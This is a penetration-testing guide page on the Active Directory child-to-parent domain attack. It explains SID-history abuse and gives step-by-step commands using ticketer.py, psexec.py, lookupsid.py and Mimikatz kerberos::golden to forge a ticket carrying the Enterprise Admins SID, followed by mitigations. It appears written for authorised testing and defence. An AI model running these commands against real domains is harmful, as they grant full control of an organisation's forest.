[Home](../README.md) / [Active Directory](README.md) / Active Directory: Domain trusts

# Child to parent domain

| Reference | Details |
|---|---|
| **Summary** | Control of a child domain can be extended to the whole forest. |
| **Impact** | Full control of the forest. |
| **Typical severity** | Critical |
| **CWE** | [CWE-269](https://cwe.mitre.org/data/definitions/269.html) |
| **Tools** | Mimikatz, Rubeus, Impacket |
| **Remediation** | Protect child domains like the root domain and separate them with forests if needed. |
| **Practice** | 3 step-by-step tests |

**On this page:** [What it is](#what-it-is) · [Information you need](#information-you-need) · [Why it works](#why-it-works) · [Tests](#tests) · [Mitigation](#mitigation)

## What it is

The domain is not a security boundary. The forest is. The `krbtgt` key of a child domain can sign a ticket that contains the SID of **Enterprise Admins** in its extra SIDs (SID history). The parent domain accepts it, because SID filtering is not applied inside a forest.

## Information you need

| Value | Source |
|---|---|
| `krbtgt` hash of the child domain | [DCSync](18-dcsync.md) |
| SID of the child domain | `Get-DomainSID` or `lookupsid.py` |
| SID of Enterprise Admins | Root domain SID followed by `-519` |

## Why it works

The attribute `sidHistory` was made for migrations. When a user moves to a new domain, the old SID is kept, so that old rights still work. Windows adds these SIDs to the access token.

A forged ticket can contain any SID in this field. Inside a forest it is not filtered. A ticket from the child domain with the SID of Enterprise Admins therefore gives the rights of that group in the parent.

The user name in the ticket does not have to exist on older systems. Updated systems check it, so use a real test account.

## Tests

Select a test to open its steps.

<details>
<summary><b>Test 1: Prove forest access</b></summary>

**Goal:** Show that the child domain controls the parent.

**Method:** Create a ticket with the extra SID and read one folder on the parent DC. Use a lab, or written approval.

**Steps**

1. Confirm that both domains are in scope.
2. From Linux, create the ticket:

```bash
ticketer.py -nthash KRBTGT_HASH -domain child.example.local -domain-sid CHILD_SID -extra-sid ROOT_SID-519 testuser
export KRB5CCNAME=testuser.ccache
```

3. Check access with one harmless command:

```bash
psexec.py child.example.local/testuser@DC01.example.local -k -no-pass -target-ip DC_IP
```

4. From Windows, check with `dir \\DC01.example.local\c$` after you load the ticket with Mimikatz or Rubeus.
5. Delete the ticket with `klist purge` and remove the ticket file.

`raiseChild.py` does all steps automatically. Do not use it on live systems, because you cannot control each step.

</details>

<details>
<summary><b>Test 2: Collect the values from Linux</b></summary>

**Goal:** Find all SIDs without a Windows host.

**Method:** Use `lookupsid.py` for both domains.

**Steps**

1. Read the SID of the child domain:

```bash
lookupsid.py child.example.local/USER@CHILD_DC_IP | grep "Domain SID"
```

2. Read the SID of the root domain and the Enterprise Admins group:

```bash
lookupsid.py child.example.local/USER@DC_IP | grep -E "Domain SID|Enterprise Admins"
```

3. Add `-519` to the SID of the root domain.

</details>

<details>
<summary><b>Test 3: Create the ticket on Windows</b></summary>

**Goal:** Prove the same result with Mimikatz.

**Method:** Check access before and after the ticket is loaded. Use a lab, or written approval.

**Steps**

1. Before the test, this command must fail:

```cmd
dir \\DC01.example.local\c$
```

2. Create the ticket. `/sids` holds the additional SID:

```
kerberos::golden /user:testuser /domain:child.example.local /sid:CHILD_SID /krbtgt:KRBTGT_HASH /sids:ROOT_SID-519 /ptt
```

3. Run `klist`, then repeat the first command. It now works.
4. Remove the ticket with `klist purge`.

With several domains, name the domain in later commands, for example `lsadump::dcsync /user:example\TEST_USER /domain:example.local`.

</details>

## Mitigation

- Treat every domain in a forest as equally important.
- Put systems that need real separation in another forest.
- Reset `krbtgt` twice after a compromise.
- Alert on tickets that contain SIDs of another domain.

---

Previous: [Domain trusts](25-trusts.md) | Next: [Cross-forest attacks](27-cross-forest.md)
